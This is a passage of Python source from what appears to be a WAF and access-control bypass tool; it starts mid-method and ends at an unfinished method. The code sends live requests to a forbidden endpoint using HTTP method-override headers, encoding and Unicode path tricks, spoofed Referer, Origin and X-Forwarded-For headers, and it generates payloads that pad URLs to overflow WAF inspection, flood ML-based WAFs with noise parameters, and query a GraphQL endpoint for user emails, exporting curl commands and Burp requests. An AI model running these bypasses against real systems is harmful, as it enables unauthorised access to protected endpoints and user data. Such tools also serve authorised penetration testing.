                            'method': 'discrepancy_method',
                            'http_method': method
                        }

                except Exception:
                    continue

        # Fallback: Try common method override techniques
        method_override_tests = [
            # Header-based method override
            ('POST', {'X-HTTP-Method-Override': 'GET'}),
            ('POST', {'X-Method-Override': 'GET'}),
            ('POST', {'X-HTTP-Method': 'GET'}),
            # Alternative methods
            ('HEAD', {}),
            ('OPTIONS', {}),
            ('TRACE', {}),
            # WebDAV methods
            ('PROPFIND', {}),
            ('PROPPATCH', {}),
        ]

        for method, headers in method_override_tests:
            try:
                self.rate_limiter.wait()

                response = self.session.request(
                    method=method,
                    url=self.forbidden_endpoint,
                    headers=headers,
                    timeout=5
                )

                if response.status_code not in [401, 403, 405, 429]:
                    return {
                        'success': True,
                        'status_code': response.status_code,
                        'method': 'common_method_override',
                        'http_method': method,
                        'headers_used': list(headers.keys()) if headers else []
                    }

            except Exception:
                continue

        # All attempts failed
        return {
            'success': False,
            'status_code': 403,
            'attempts': len(method_discrepancies) + len(method_override_tests),
            'message': 'All method override attempts failed'
        }

    def _execute_encoding_evasion(self) -> Dict:
        """
        Execute encoding evasion technique using discovered discrepancies

        Strategy:
        1. Use encodings from discovered "Encoding Confusion" discrepancies
        2. Try multiple encoding techniques
        3. Fallback to common encoding variations
        """
        # First, try encodings from discovered discrepancies
        encoding_discrepancies = [
            d for d in self.discrepancies
            if d.get('type') == 'Encoding Confusion'
        ]

        if encoding_discrepancies:
            # Sort by severity
            severity_order = {'CRITICAL': 0, 'HIGH': 1, 'MEDIUM': 2, 'LOW': 3}
            encoding_discrepancies.sort(
                key=lambda x: severity_order.get(x.get('severity', 'LOW'), 99)
            )

            # Try top 3 discovered encoding variants
            for discrepancy in encoding_discrepancies[:3]:
                try:
                    self.rate_limiter.wait()

                    encoded_variant = discrepancy.get('encoded_variant', '')
                    if not encoded_variant:
                        continue

                    # Build URL with the encoding that worked
                    test_url = f"{self.parsed_url.scheme}://{self.parsed_url.netloc}{encoded_variant}"

                    response = self.session.get(test_url, timeout=5)

                    if response.status_code not in [401, 403, 429]:
                        return {
                            'success': True,
                            'status_code': response.status_code,
                            'method': 'discrepancy_encoding',
                            'encoding_used': encoded_variant
                        }

                except Exception:
                    continue

        # Fallback: Try common encoding techniques
        base_path = self.parsed_url.path
        common_encodings = [
            urllib.parse.quote(base_path, safe=''),                    # Full URL encoding
            urllib.parse.quote(base_path, safe='/'),                   # Encode non-slash
            urllib.parse.quote(urllib.parse.quote(base_path, safe='')), # Double encoding
            base_path.replace('/', '%2f'),                             # Encode slash
            base_path.replace('/', '%252f'),                           # Double-encode slash
            base_path.replace(' ', '%20'),                             # Encode spaces
            base_path.replace(' ', '+'),                               # Plus encoding
            # Unicode variations
            base_path.replace('/', '\u2044'),                          # Unicode slash
            base_path.replace('/', '\uff0f'),                          # Fullwidth slash
            # Mixed encodings
            base_path.replace('/', '/%2F'),                            # Mixed case
        ]

        for encoded_path in common_encodings:
            try:
                self.rate_limiter.wait()

                test_url = f"{self.parsed_url.scheme}://{self.parsed_url.netloc}{encoded_path}"
                response = self.session.get(test_url, timeout=5)

                if response.status_code not in [401, 403, 429]:
                    return {
                        'success': True,
                        'status_code': response.status_code,
                        'method': 'common_encoding',
                        'encoding_used': encoded_path
                    }

            except Exception:
                continue

        # All attempts failed
        return {
            'success': False,
            'status_code': 403,
            'attempts': len(encoding_discrepancies) + len(common_encodings),
            'message': 'All encoding evasion attempts failed'
        }

    def _execute_referer_spoofing(self) -> Dict:
        """
        Execute referer/origin spoofing technique

        Strategy:
        1. Try multiple referer/origin combinations
        2. Include same-origin, localhost, and internal IP variations
        3. Test with and without additional headers
        """
        # Multiple referer/origin combinations to try
        base_origin = f"{self.parsed_url.scheme}://{self.parsed_url.netloc}"

        referer_tests = [
            # Same origin (most common bypass)
            {
                'Referer': f"{base_origin}/",
                'Origin': base_origin
            },
            # Localhost variations
            {
                'Referer': 'http://localhost/',
                'Origin': 'http://localhost'
            },
            {
                'Referer': 'http://127.0.0.1/',
                'Origin': 'http://127.0.0.1'
            },
            # Internal IP ranges
            {
                'Referer': 'http://192.168.1.1/',
                'Origin': 'http://192.168.1.1'
            },
            {
                'Referer': 'http://10.0.0.1/',
                'Origin': 'http://10.0.0.1'
            },
            # Referer only (no Origin)
            {
                'Referer': f"{base_origin}/"
            },
            # Origin only (no Referer)
            {
                'Origin': base_origin
            },
            # With additional spoofing headers
            {
                'Referer': f"{base_origin}/",
                'Origin': base_origin,
                'X-Forwarded-For': '127.0.0.1',
                'X-Real-IP': '127.0.0.1'
            },
            # Null origin (CORS bypass)
            {
                'Origin': 'null'
            },
            # Arbitrary trusted domains (common misconfigurations)
            {
                'Referer': 'https://www.google.com/',
                'Origin': 'https://www.google.com'
            }
        ]

        for headers in referer_tests:
            try:
                self.rate_limiter.wait()

                response = self.session.get(
                    self.forbidden_endpoint,
                    headers=headers,
                    timeout=5
                )

                if response.status_code not in [401, 403, 429]:
                    return {
                        'success': True,
                        'status_code': response.status_code,
                        'method': 'referer_spoofing',
                        'headers_used': list(headers.keys())
                    }

            except Exception:
                continue

        # All attempts failed
        return {
            'success': False,
            'status_code': 403,
            'attempts': len(referer_tests),
            'message': 'All referer/origin spoofing attempts failed'
        }


class BypassGenerator:
    """
    Generates custom bypass payloads based on discovered discrepancies.
    """
    
    def __init__(self, discrepancies: List[Dict], stack_info: Dict, forbidden_endpoint: str = ''):
        self.discrepancies = discrepancies
        self.stack_info = stack_info
        self.forbidden_endpoint = forbidden_endpoint
        self.bypasses = []
        self._bypass_semantic_keys: set = set()
    
    def generate_all_bypasses(self):
        """Generate bypasses for each discrepancy"""
        print("\n🛠️ Phase 4: Custom Bypass Generation")
        print("=" * 70)

        if not self.discrepancies:
            print("  ⚠️ No discrepancies found - no bypasses to generate")
            return []

        # Reset semantic dedup set per ogni generazione
        self._bypass_semantic_keys = set()

        print(f"  📊 Generating bypasses for {len(self.discrepancies)} discrepancies...")
        
        # Dispatch on a canonical *category* resolved from the (drift-prone)
        # human-readable `type` label, so variants like 'Header Confusion Bypass'
        # or 'Method Confusion - OPTIONS' reach the right generator (D1), and a
        # CONFIRMED bypass whose type has no dedicated generator is never silently
        # dropped — it falls back to a generic bypass entry (D2).
        generators = self._category_generators()
        for discrepancy in self.discrepancies:
            label = discrepancy.get('type', '')
            category = bypass_types.resolve_category(label)
            generator = generators.get(category)
            try:
                if generator is not None:
                    if category == bypass_types.ANCHOR_TAG and not discrepancy.get('is_confirmed_bypass'):
                        # Anchor tag: only actionable for confirmed bypasses
                        continue
                    generator(discrepancy)
                elif discrepancy.get('is_confirmed_bypass'):
                    print(f"  ⚠️  No dedicated generator for '{label}' — emitting generic bypass")
                    self._generate_generic_bypass(discrepancy)
            except Exception as exc:
                # R4: a single malformed discrepancy must not abort Phase 4/5/6
                # for every other already-confirmed bypass.
                print(f"  ⚠️  Skipping bypass for '{label}': {exc}")
                continue

        # Issue #70: tag every bypass with its purpose/scope so downstream
        # callers (reports, fused output, future on-demand evasion) can
        # separate path-forbidden access bypasses from IDOR-style path
        # pivots. All traceroute-generated bypasses are "access" by
        # construction today; `_purpose_for_bypass` is the single hook
        # that future generators or discrepancy types can specialize
        # (e.g. an IDOR-flavoured path-traversal discrepancy).
        for b in self.bypasses:
            b.setdefault('purpose', self._purpose_for_bypass(b))

        print(f"\n  ✅ Generated {len(self.bypasses)} bypass techniques")
        return self.bypasses

    # Issue #70: canonical set of bypass purposes. Keep small and additive.
    PURPOSE_ACCESS = 'access'   # defeat an access-control block on a path
    PURPOSE_IDOR = 'idor'       # cross-user object access via path manipulation
    _VALID_PURPOSES = frozenset({PURPOSE_ACCESS, PURPOSE_IDOR})

    def _purpose_for_bypass(self, bypass: Dict) -> str:
        """Infer the bypass purpose from its payload and discovery context.

        Default: 'access' — path bypasses exist to defeat 401/403 on a
        forbidden endpoint. 'idor' is set when the originating discrepancy
        or the bypass URL carries an explicit object-id pivot marker.
        """
        # Explicit override on the discrepancy or the bypass itself wins.
        for container in (bypass, bypass.get('discrepancy') or {}):
            p = container.get('purpose')
            if p in self._VALID_PURPOSES:
                return p
        # Heuristic for idor: the discrepancy description or the bypass url
        # mentions id manipulation (e.g. /users/1 -> /users/2 via encoded
        # separators). Conservative — default to access on any ambiguity.
        disc = bypass.get('discrepancy') or {}
        txt = f"{disc.get('description', '')} {bypass.get('url', '')}".lower()
        if 'idor' in txt or '../users/' in txt or '/user/../' in txt:
            return self.PURPOSE_IDOR
        return self.PURPOSE_ACCESS

    def _category_generators(self) -> Dict:
        """Map canonical bypass categories to their generator methods."""
        return {
            bypass_types.HEADER_CONFUSION: self._generate_header_bypass,
            bypass_types.METHOD_CONFUSION: self._generate_method_bypass,
            bypass_types.PATH: self._generate_path_bypass,
            bypass_types.PROTOCOL_CONFUSION: self._generate_protocol_bypass,
            bypass_types.ENCODING_CONFUSION: self._generate_encoding_bypass,
            bypass_types.NESTED_ENCODING: self._generate_nested_encoding_bypass,
            bypass_types.ANCHOR_TAG: self._generate_anchor_tag_bypass,
            bypass_types.ADVANCED_STATISTICAL: self._generate_advanced_statistical_bypass,
            bypass_types.SEMANTIC_EVOLUTIONARY: self._generate_semantic_evolutionary_bypass,
            bypass_types.GRAPH_OPTIMIZED: self._generate_graph_optimized_bypass,
            bypass_types.BUFFER: self._generate_buffer_boundary_bypass,
            bypass_types.TCP_FRAGMENTATION: self._generate_tcp_fragmentation_bypass,
            bypass_types.ML_WAF_EVASION: self._generate_ml_evasion_bypass,
            bypass_types.GRAPHQL_REST: self._generate_graphql_rest_bypass,
            bypass_types.CONTENT_TYPE: self._generate_content_type_bypass,
        }

    def _generate_generic_bypass(self, discrepancy: Dict):
        """Build a minimal bypass entry for a CONFIRMED discrepancy whose type has
        no dedicated generator, so it is never silently dropped (finding D2)."""
        url = (discrepancy.get('forbidden_url') or discrepancy.get('test_url')
               or self.forbidden_endpoint)
        method = discrepancy.get('method', 'GET')
        headers = discrepancy.get('headers') or {}
        label = discrepancy.get('type', 'Unknown')
        bypass = {
            'id': f"bypass_{len(self.bypasses) + 1}",
            'type': label,
            'discrepancy': discrepancy,
            'severity': discrepancy.get('severity', 'MEDIUM'),
            'method': method,
            'url': url,
            'headers': headers,
            'description': f"Confirmed discrepancy bypass: {discrepancy.get('test_name', label)}",
            'curl_command': self._generate_curl(url, method, headers),
            'causal_trace': self._make_causal_trace(discrepancy),
        }
        if not self._is_semantic_duplicate(bypass):
            self.bypasses.append(bypass)
    
    # ------------------------------------------------------------------
    # Deduplicazione semantica — TASK 2.5
    # ------------------------------------------------------------------

    @staticmethod
    def _canonicalize_path_transform(url: str) -> str:
        """
        Classifica la categoria di trasformazione applicata al path,
        non il path risultante — per deduplicazione semantica.
        """
        path = urllib.parse.urlparse(url).path.lower()
        if re.search(r'%[0-9a-f]{2}', path):
            return 'encoding'
        if '\u2215' in path or '\u29f8' in path or '%e2%80%8b' in path.lower():
            return 'unicode'
        if re.search(r'/\./|/\.\.$|/\.\.|\./', path):
            return 'dot_segment'
        if re.search(r'/[a-z]+[A-Z]|/[A-Z][a-z]', urllib.parse.urlparse(url).path):
            return 'case'
        if path.endswith('/') or path.endswith('/.') or path.endswith('/..'):
            return 'trailing'
        return 'other'

    def _is_semantic_duplicate(self, bypass: dict) -> bool:
        """
        Ritorna True se un bypass semanticamente equivalente è già stato
        aggiunto. Tra duplicati sopravvive quello con severity più alta
        (gestito dal chiamante: non appendere se già presente).
        """
        btype = bypass.get('type', '')

        if btype in ('Header Confusion', 'Advanced Statistical Bypass'):
            key = (btype,
                   frozenset(bypass.get('headers', {}).keys()),
                   bypass.get('method', 'GET'))
        elif btype in ('Path Normalization', 'Semantic Evolutionary Bypass',
                       'Encoding Confusion'):
            url = bypass.get('url', bypass.get('test_url', ''))
            key = (btype, self._canonicalize_path_transform(url))
        elif btype == 'Method Confusion':
            key = (btype, bypass.get('method', ''))
        elif btype == 'Nested Encoding':
            # Due suffix che usano la stessa tecnica base (es. %2500.md e %2500.pdf)
            # sono semanticamente identici: stessa trasformazione, estensione diversa.
            # La chiave canonicalizza al pattern di tecnica ignorando l'estensione finale.
            suffix = bypass.get('discrepancy', {}).get('encoded_path',
                     bypass.get('discrepancy', {}).get('variant', ''))
            # Estrai solo la parte di trasformazione prima del punto (es. '%2500' da '%2500.md')
            technique = suffix.split('.')[0] if suffix else suffix
            key = (btype, technique)
        else:
            key = (btype,
                   str(bypass.get('headers', {})),
                   bypass.get('url', ''))

        if key in self._bypass_semantic_keys:
            return True
        self._bypass_semantic_keys.add(key)
        return False

    # ------------------------------------------------------------------
    # Causal trace — TASK 2.6
    # ------------------------------------------------------------------

    _LAYER_BY_TYPE = {
        'Header Confusion': 'WAF/CDN',
        'Advanced Statistical Bypass': 'WAF/CDN',
        'Path Normalization': 'WAF/Proxy',
        'Semantic Evolutionary Bypass': 'WAF/Proxy',
        'Encoding Confusion': 'WAF/CDN',
        'Method Confusion': 'WAF',
        'Protocol Confusion': 'CDN/Proxy',
        'Anchor Tag Mutation': 'WAF/Application',
        'Graph Optimized Bypass': 'WAF/CDN',
    }

    def _identify_bypassed_layer(self, discrepancy: dict) -> str:
        """
        Determina il layer aggirato dal tipo di discrepancy.
        Fallback: cerca nel stack_info se disponibile.
        """
        btype = discrepancy.get('type', '')
        return self._LAYER_BY_TYPE.get(btype, 'Unknown')

    def _make_causal_trace(self, discrepancy: dict) -> dict:
        """Popola il causal_trace da propagare nel bypass dict."""
        return {
            'layer_bypassed': self._identify_bypassed_layer(discrepancy),
            'primary_evidence': discrepancy.get('evidence', ''),
            'discrepancy_type': discrepancy.get('type', ''),
            'bayesian_probability': discrepancy.get('bayesian_probability'),
            'source': discrepancy.get('source', 'classic'),
        }

    def _generate_content_type_bypass(self, discrepancy: Dict):
        """Generate a Content-Type confusion bypass (access via Content-Type header).

        Conserva l'header Content-Type confermato (+ metodo POST) nel bypass, così
        il validator lo riproduce — a differenza del vecchio fallback generico che
        perdeva l'header. È un bypass di PATH/accesso (access-only nel crawler)."""
        url = discrepancy.get('forbidden_url') or self.forbidden_endpoint
        headers = dict(discrepancy.get('headers') or {})
        ct = discrepancy.get('content_type', headers.get('Content-Type', ''))
        if ct and 'Content-Type' not in headers:
            headers['Content-Type'] = ct
        method = discrepancy.get('method', 'POST')
        bypass = {
            'id': f"bypass_{len(self.bypasses) + 1}",
            'type': 'Content-Type Confusion',
            'discrepancy': discrepancy,
            'severity': discrepancy.get('severity', 'MEDIUM'),
            'method': method,
            'url': url,
            'headers': headers,
            'description': f"Content-Type confusion bypass: {ct!r}",
            'curl_command': self._generate_curl(url, method, headers),
            'causal_trace': self._make_causal_trace(discrepancy),
        }
        if not self._is_semantic_duplicate(bypass):
            self.bypasses.append(bypass)

    def _generate_header_bypass(self, discrepancy: Dict):
        """Generate header-based bypass"""
        url = discrepancy.get('forbidden_url') or self.forbidden_endpoint
        headers = discrepancy.get('headers') or {}
        test_name = discrepancy.get('test_name', 'unknown')
        bypass = {
            'id': f"bypass_{len(self.bypasses) + 1}",
            'type': 'Header Confusion',
            'discrepancy': discrepancy,
            'severity': discrepancy.get('severity', 'MEDIUM'),
            'method': 'GET',
            'url': url,
            'headers': headers,
            'description': f"Header confusion bypass: {test_name}",
            'curl_command': self._generate_curl(url, 'GET', headers),
            'causal_trace': self._make_causal_trace(discrepancy),
        }
        if not self._is_semantic_duplicate(bypass):
            self.bypasses.append(bypass)

    def _generate_method_bypass(self, discrepancy: Dict):
        """Generate method-based bypass"""
        method = discrepancy.get('method', 'GET')
        url = discrepancy.get('forbidden_url') or self.forbidden_endpoint
        bypass = {
            'id': f"bypass_{len(self.bypasses) + 1}",
            'type': 'Method Confusion',
            'discrepancy': discrepancy,
            'severity': discrepancy.get('severity', 'MEDIUM'),
            'method': method,
            'url': url,
            'headers': {},
            'description': f"HTTP method bypass using {method}",
            'curl_command': self._generate_curl(url, method, {}),
            'causal_trace': self._make_causal_trace(discrepancy),
        }
        if not self._is_semantic_duplicate(bypass):
            self.bypasses.append(bypass)

    def _generate_path_bypass(self, discrepancy: Dict):
        """Generate path-based bypass"""
        bypass = {
            'id': f"bypass_{len(self.bypasses) + 1}",
            'type': 'Path Normalization',
            'discrepancy': discrepancy,
            'severity': discrepancy.get('severity', 'MEDIUM'),
            'method': 'GET',
            'url': discrepancy['test_url'],
            'headers': {},
            'description': f"Path normalization bypass: {discrepancy['variant']}",
            'curl_command': self._generate_curl(discrepancy['test_url'], 'GET', {}),
            'causal_trace': self._make_causal_trace(discrepancy),
        }
        if not self._is_semantic_duplicate(bypass):
            self.bypasses.append(bypass)

    def _generate_protocol_bypass(self, discrepancy: Dict):
        """Generate protocol-based bypass"""
        bypass = {
            'id': f"bypass_{len(self.bypasses) + 1}",
            'type': 'Protocol Confusion',
            'discrepancy': discrepancy,
            'severity': discrepancy.get('severity', 'MEDIUM'),
            'method': 'GET',
            'url': discrepancy['forbidden_url'],
            'headers': {},
            'description': f"Protocol confusion bypass: {discrepancy['test']}",
            'curl_command': f"# Use HTTP/1.0: curl --http1.0 '{discrepancy['forbidden_url']}'",
            'causal_trace': self._make_causal_trace(discrepancy),
        }
        if not self._is_semantic_duplicate(bypass):
            self.bypasses.append(bypass)

    def _generate_encoding_bypass(self, discrepancy: Dict):
        """Generate encoding-based bypass"""
        bypass = {
            'id': f"bypass_{len(self.bypasses) + 1}",
            'type': 'Encoding Confusion',
            'discrepancy': discrepancy,
            'severity': discrepancy.get('severity', 'MEDIUM'),
            'method': 'GET',
            'url': discrepancy['test_url'],
            'headers': {},
            'description': f"Encoding confusion bypass: {discrepancy['encoded_variant']}",
            'curl_command': self._generate_curl(discrepancy['test_url'], 'GET', {}),
            'causal_trace': self._make_causal_trace(discrepancy),
        }
        if not self._is_semantic_duplicate(bypass):
            self.bypasses.append(bypass)

    def _generate_nested_encoding_bypass(self, discrepancy: Dict):
        """Generate bypass from Nested Encoding / Extension Suffix discrepancy.

        Handles two source patterns:
        - Extension Suffix Bypass: discrepancy['test_url'] is the full URL
          (e.g. https://target/ftp/eastere.gg%2500.md)
        - Path-relative encoding: discrepancy['encoded_path'] is a relative path
          appended to forbidden_endpoint (e.g. /%2561dmin)
        """
        test_url = discrepancy.get('test_url', '')
        suffix   = discrepancy.get('encoded_path', discrepancy.get('variant', ''))

        # Fallback: reconstruct URL from forbidden_endpoint + encoded_path
        if not test_url and suffix:
            base = discrepancy.get('forbidden_url', self.forbidden_endpoint)
            test_url = f"{base}{suffix}"

        if not test_url:
            return
        bypass = {
            'id':           f"bypass_{len(self.bypasses) + 1}",
            'type':         'Nested Encoding',
            'discrepancy':  discrepancy,
            'severity':     discrepancy.get('severity', 'HIGH'),
            'method':       'GET',
            'url':          test_url,
            'headers':      {},
            'description':  f"Extension suffix encoding bypass: {suffix!r}",
            'curl_command': self._generate_curl(test_url, 'GET', {}),
            'causal_trace': self._make_causal_trace(discrepancy),
        }
        if not self._is_semantic_duplicate(bypass):
            self.bypasses.append(bypass)

    def _generate_anchor_tag_bypass(self, discrepancy: Dict):
        """Generate anchor tag mutation bypass (only called for confirmed bypasses)."""
        import urllib.parse as _up
        import shlex as _shlex
        method = discrepancy.get('method', 'POST')
        url = discrepancy.get('forbidden_url', '')
        payload = discrepancy.get('payload', '')
        mp = discrepancy.get('mutation_point', '')

        if method == 'GET':
            bypass_url = url  # already contains ?q=... from tester
            curl_cmd = f"curl -i {_shlex.quote(bypass_url)}"
            curl_data = {'method': 'GET', 'path': _up.urlparse(bypass_url).path,
                         'query': _up.urlparse(bypass_url).query}
        else:
            bypass_url = url
            encoded = _up.urlencode({'input': payload, 'q': payload})
            curl_cmd = (f"curl -i -X POST "
                        f"-H 'Content-Type: application/x-www-form-urlencoded' "
                        f"-d {_shlex.quote(encoded)} {_shlex.quote(bypass_url)}")
            curl_data = {'method': 'POST', 'data': encoded,
                         'headers': {'Content-Type': 'application/x-www-form-urlencoded'}}

        bypass = {
            'id': f"bypass_{len(self.bypasses) + 1}",
            'type': 'Anchor Tag Mutation',
            'discrepancy': discrepancy,
            'severity': discrepancy.get('severity', 'CRITICAL'),
            'method': method,
            'url': bypass_url,
            'headers': curl_data.get('headers', {}),
            'payload': payload,
            'description': (f"WAF bypass via <a> tag mutation [{mp}]: "
                            f"{discrepancy.get('description', '')}"),
            'curl_command': curl_cmd,
            'curl_data': curl_data,
            'causal_trace': self._make_causal_trace(discrepancy),
        }
        if not self._is_semantic_duplicate(bypass):
            self.bypasses.append(bypass)

    def _generate_advanced_statistical_bypass(self, discrepancy: Dict):
        """Generate bypass from Advanced Statistical discrepancy."""
        url = discrepancy.get('url', discrepancy.get('forbidden_url', ''))
        headers = discrepancy.get('headers', {})
        bypass = {
            'id': f"bypass_{len(self.bypasses) + 1}",
            'type': 'Advanced Statistical Bypass',
            'discrepancy': discrepancy,
            'severity': discrepancy.get('severity', 'HIGH'),
            'method': discrepancy.get('method', 'GET'),
            'url': url,
            'headers': headers,
            'source': 'advanced',
            'description': (
                f"Advanced statistical bypass: {discrepancy.get('evidence', '')}"
            ),
            'curl_command': self._generate_curl(
                url, discrepancy.get('method', 'GET'), headers
            ),
            'causal_trace': self._make_causal_trace(discrepancy),
        }
        if not self._is_semantic_duplicate(bypass):
            self.bypasses.append(bypass)

    def _generate_semantic_evolutionary_bypass(self, discrepancy: Dict):
        """Generate bypass from Semantic Evolutionary discrepancy."""
        forbidden_url = discrepancy.get('forbidden_url', '')
        evolved_payload = discrepancy.get('evolved_payload', '')
        url = discrepancy.get('url', forbidden_url)
        bypass = {
            'id': f"bypass_{len(self.bypasses) + 1}",
            'type': 'Semantic Evolutionary Bypass',
            'discrepancy': discrepancy,
            'severity': discrepancy.get('severity', 'HIGH'),
            'method': 'GET',
            'url': url,
            'headers': {},
            'payload': evolved_payload,
            'source': 'advanced',
            'description': (
                f"Semantic evolutionary bypass via {discrepancy.get('mutation_operator', 'mutation')}: "
                f"{evolved_payload[:60]}"
            ),
            'curl_command': self._generate_curl(url, 'GET', {}),
            'causal_trace': self._make_causal_trace(discrepancy),
        }
        if not self._is_semantic_duplicate(bypass):
            self.bypasses.append(bypass)

    def _generate_graph_optimized_bypass(self, discrepancy: Dict):
        """Generate bypass from Graph Optimized A* attack chain."""
        url = discrepancy.get('url', discrepancy.get('forbidden_url', ''))
        headers = discrepancy.get('headers', {})
        bypass = {
            'id': f"bypass_{len(self.bypasses) + 1}",
            'type': 'Graph Optimized Bypass',
            'discrepancy': discrepancy,
            'severity': discrepancy.get('severity', 'HIGH'),
            'method': discrepancy.get('method', 'GET'),
            'url': url,
            'headers': headers,
            'source': 'advanced',
            'description': (
                f"Graph A* optimized bypass — technique: {discrepancy.get('technique', 'unknown')}"
            ),
            'curl_command': self._generate_curl(
                url, discrepancy.get('method', 'GET'), headers
            ),
            'causal_trace': self._make_causal_trace(discrepancy),
        }
        if not self._is_semantic_duplicate(bypass):
            self.bypasses.append(bypass)

    def _generate_buffer_boundary_bypass(self, discrepancy: Dict):
        """Generate bypasses from Buffer Boundary discrepancy (large URL accepted by backend)."""
        forbidden_url = discrepancy.get('forbidden_url', discrepancy.get('url', ''))
        if not forbidden_url:
            return
        # Try path padding to push past WAF inspection limits
        parsed = urllib.parse.urlparse(forbidden_url)
        path = parsed.path
        for padding_size in [256, 512, 2048]:
            padding = 'A' * padding_size
            padded_url = f"{parsed.scheme}://{parsed.netloc}{path}?padding={padding}"
            bypass = {
                'id': f"bypass_{len(self.bypasses) + 1}",
                'type': 'Buffer Boundary',
                'discrepancy': discrepancy,
                'severity': 'MEDIUM',
                'method': 'GET',
                'url': padded_url,
                'headers': {},
                'source': 'buffer_boundary',
                'description': f"Buffer boundary bypass — URL padded to overflow WAF inspection buffer ({padding_size} bytes padding)",
                'curl_command': self._generate_curl(padded_url, 'GET', {}),
                'causal_trace': self._make_causal_trace(discrepancy),
            }
            if not self._is_semantic_duplicate(bypass):
                self.bypasses.append(bypass)

    def _generate_tcp_fragmentation_bypass(self, discrepancy: Dict):
        """Generate bypass suggestion for TCP fragmentation (requires network-level tool)."""
        payload = discrepancy.get('payload', {})
        forbidden_url = discrepancy.get('forbidden_url', discrepancy.get('url', ''))
        if not forbidden_url:
            return
        bypass = {
            'id': f"bypass_{len(self.bypasses) + 1}",
            'type': 'TCP Fragmentation',
            'discrepancy': discrepancy,
            'severity': 'HIGH',
            'method': 'GET',
            'url': forbidden_url,
            'headers': {},
            'source': 'tcp_fragmentation',
            'description': (
                "TCP fragmentation bypass — split HTTP request across TCP segments to evade "
                "WAF deep-packet inspection. Requires low-level socket or scapy."
            ),
            'manual_payload': payload,
            'curl_command': f"# TCP fragmentation requires raw socket — use scapy or fragrouter\n"
                            f"# Target: {forbidden_url}\n"
                            f"# Part 1: {payload.get('part1', 'GET /adm')}\n"
                            f"# Part 2: {payload.get('part2', 'in HTTP/1.1...')}",
            'causal_trace': self._make_causal_trace(discrepancy),
        }
        if not self._is_semantic_duplicate(bypass):
            self.bypasses.append(bypass)

    def _generate_ml_evasion_bypass(self, discrepancy: Dict):
        """Generate bypass from ML WAF Evasion discrepancy (context window overflow)."""
        forbidden_url = discrepancy.get('forbidden_url', discrepancy.get('url', ''))
        if not forbidden_url:
            return
        parsed = urllib.parse.urlparse(forbidden_url)
        path = parsed.path
        # Technique: inflate the request with irrelevant tokens to exceed ML model context window
        noise = 'a=1&' * 200  # large query string of meaningless params
        evasion_url = f"{parsed.scheme}://{parsed.netloc}{path}?{noise}"
        bypass = {
            'id': f"bypass_{len(self.bypasses) + 1}",
            'type': 'ML WAF Evasion',
            'discrepancy': discrepancy,
            'severity': 'HIGH',
            'method': 'GET',
            'url': evasion_url,
            'headers': {'X-Forwarded-For': '127.0.0.1', 'X-Real-IP': '127.0.0.1'},
            'source': 'ml_evasion',
            'description': (
                "ML WAF evasion — context window overflow: inflate request with 200+ "
                "noise parameters to push the actual attack token past the model's inspection window"
            ),
            'curl_command': self._generate_curl(
                evasion_url, 'GET', {'X-Forwarded-For': '127.0.0.1'}
            ),
            'causal_trace': self._make_causal_trace(discrepancy),
        }
        if not self._is_semantic_duplicate(bypass):
            self.bypasses.append(bypass)

    def _generate_graphql_rest_bypass(self, discrepancy: Dict):
        """Generate bypass from GraphQL batch query accepted on REST endpoint."""
        forbidden_url = discrepancy.get('forbidden_url', discrepancy.get('url', ''))
        if not forbidden_url:
            return
        parsed = urllib.parse.urlparse(forbidden_url)
        path = parsed.path
        graphql_url = f"{parsed.scheme}://{parsed.netloc}/graphql"
        bypass = {
            'id': f"bypass_{len(self.bypasses) + 1}",
            'type': 'GraphQL-REST Confusion',
            'discrepancy': discrepancy,
            'severity': 'MEDIUM',
            'method': 'POST',
            'url': graphql_url,
            'headers': {'Content-Type': 'application/json'},
            'source': 'graphql_rest_confusion',
            'description': (
                f"GraphQL-REST gateway confusion — REST endpoint '{path}' also "
                "accessible via GraphQL batching. WAF may not inspect GraphQL POST body."
            ),
            'body': f'{{"query":"{{ users {{ id email }} }}"}}',
            'curl_command': (
                f"curl -i -X POST -H 'Content-Type: application/json' "
                f"-d '{{\"query\":\"{{ users {{ id email }} }}\"}}' '{graphql_url}'"
            ),
            'causal_trace': self._make_causal_trace(discrepancy),
        }
        if not self._is_semantic_duplicate(bypass):
            self.bypasses.append(bypass)

    def _generate_curl(self, url: str, method: str, headers: Dict) -> str:
        """Generate curl command"""
        cmd = ['curl', '-i']

        if method != 'GET':
            cmd.append(f'-X {method}')

        for header, value in headers.items():
            cmd.append(f"-H '{header}: {value}'")

        cmd.append(f"'{url}'")

        return ' '.join(cmd)

    def prioritize_bypasses(self) -> List[Dict]:
        """
        Prioritize bypasses by severity and likelihood of success.
        Returns sorted list with CRITICAL first.
        """
        priority_order = {'CRITICAL': 4, 'HIGH': 3, 'MEDIUM': 2, 'LOW': 1, 'INFO': 0}

        sorted_bypasses = sorted(
            self.bypasses,
            key=lambda x: (
                priority_order.get(x.get('severity', 'INFO'), 0),
                x.get('discrepancy', {}).get('cvss_score', 0.0)
            ),
            reverse=True
        )

        # Add priority ranking
        for idx, bypass in enumerate(sorted_bypasses, 1):
            bypass['priority_rank'] = idx
            bypass['priority_level'] = 'P1' if bypass.get('severity') == 'CRITICAL' else \
                                      'P2' if bypass.get('severity') == 'HIGH' else \
                                      'P3' if bypass.get('severity') == 'MEDIUM' else 'P4'

        return sorted_bypasses

    def generate_burp_json(self, filename: Optional[str] = None) -> str:
        """
        Generate Burp Suite compatible JSON format for import.
        Can be imported via Burp Proxy > Import requests from file.
        """
        if not filename:
            timestamp = int(time.time())
            filename = f"burp_bypasses_{timestamp}.json"

        burp_requests = []

        for bypass in self.bypasses:
            # Build Burp Suite request format
            burp_req = {
                'host': urlparse(bypass['url']).netloc,
                'port': 443 if urlparse(bypass['url']).scheme == 'https' else 80,
                'protocol': urlparse(bypass['url']).scheme,
                'url': bypass['url'],
                'method': bypass.get('method', 'GET'),
                'headers': [],
                'body': bypass.get('data', ''),
                'comment': f"[{bypass.get('severity', 'MEDIUM')}] {bypass.get('description', '')}",
                'highlight': self._get_burp_highlight(bypass.get('severity', 'MEDIUM'))
            }

            # Add headers
            for header_name, header_value in bypass.get('headers', {}).items():
                burp_req['headers'].append({
                    'name': header_name,
                    'value': header_value
                })

            burp_requests.append(burp_req)

        # Write to file
        with open(filename, 'w') as f:
            json.dump({'requests': burp_requests}, f, indent=2)

        print(f"\n💾 Burp Suite JSON: {filename}")
        return filename

    def _get_burp_highlight(self, severity: str) -> str:
        """Map severity to Burp Suite highlight colors"""
        color_map = {
            'CRITICAL': 'red',
            'HIGH': 'orange',
            'MEDIUM': 'yellow',
            'LOW': 'green',
            'INFO': 'gray'
        }
        return color_map.get(severity, 'gray')

    def suggest_attack_chains(self) -> List[Dict]:
